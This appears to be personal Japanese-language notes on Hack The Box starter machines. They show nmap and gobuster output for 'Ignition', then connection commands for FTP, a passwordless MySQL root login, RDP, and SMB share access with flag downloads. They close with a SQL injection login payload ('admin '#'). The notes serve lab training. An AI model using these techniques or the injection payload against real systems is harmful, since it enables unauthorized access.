# Machine - Ignition

イントロのマシン

名前解決に関する問題。
#/etc/hosts でvirtual host nameを設定すると名前解決できる。

## port scan

#ポート80 は #httpd #nginx

```text
┌──(kali㉿kali)-[~/htb]
└─$ nmap -sV -sC -Pn ignition.htb
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-13 20:32 EST
Nmap scan report for ignition.htb (10.129.70.10)
Host is up (0.17s latency).
Not shown: 986 closed ports
PORT     STATE    SERVICE        VERSION
80/tcp   open     http           nginx 1.14.2
|_http-server-header: nginx/1.14.2
|_http-title: Home page
340/tcp  filtered unknown
1043/tcp filtered boinc
1061/tcp filtered kiosk
1069/tcp filtered cognex-insight
2111/tcp filtered kx
3905/tcp filtered mupdate
5859/tcp filtered wherehoo
6646/tcp filtered unknown
7004/tcp filtered afs3-kaserver
7920/tcp filtered unknown
8402/tcp filtered abarsd
9050/tcp filtered tor-socks
9502/tcp filtered unknown

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.53 seconds
                                                                
```

## Enumulation


```text
┌──(kali㉿kali)-[~/htb/Ignition] 
└─$ gobuster dir -u ignition.htb -w ~/wordlist/common.txt           
===============================================================
Gobuster v3.1.0                  
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://ignition.htb
[+] Method:                  GET 
[+] Threads:                 10  
[+] Wordlist:                /home/kali/wordlist/common.txt
[+] Negative Status codes:   404 
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s 
===============================================================
2021/11/13 20:52:50 Starting gobuster in directory enumeration mode 
===============================================================
/0                    (Status: 200) [Size: 25803]
/admin                (Status: 200) [Size: 7092] 
/catalog              (Status: 302) [Size: 0] [--> http://ignition.htb/]
/checkout             (Status: 302) [Size: 0] [--> http://ignition.htb/checkout/cart/]
/cms                  (Status: 200) [Size: 25817]                                      
/contact              (Status: 200) [Size: 28673]                                      
/enable-cookies       (Status: 200) [Size: 27176]                                      
/errors               (Status: 301) [Size: 185] [--> http://ignition.htb/errors/]     
/Home                 (Status: 301) [Size: 0] [--> http://ignition.htb/home]          
/home                 (Status: 200) [Size: 25802]                                      
/index.php            (Status: 200) [Size: 25815]                                      
/media                (Status: 301) [Size: 185] [--> http://ignition.htb/media/]      
/opt                  (Status: 301) [Size: 185] [--> http://ignition.htb/opt/]        
/rest                 (Status: 400) [Size: 52]                                         
/robots               (Status: 200) [Size: 1]                                          
/robots.txt           (Status: 200) [Size: 1]                                          
/setup                (Status: 301) [Size: 185] [--> http://ignition.htb/setup/]      
/soap                 (Status: 200) [Size: 391]                                        
/static               (Status: 301) [Size: 185] [--> http://ignition.htb/static/]     
/wishlist             (Status: 302) [Size: 0] [--> http://ignition.htb/customer/account/login/referer/aHR0cDovL2lnbml0aW9uLmh0Yi93aXNob
GlzdA%2C%2C/]
           
```

## Access

FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp crocodile.htb                                                         
```

MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```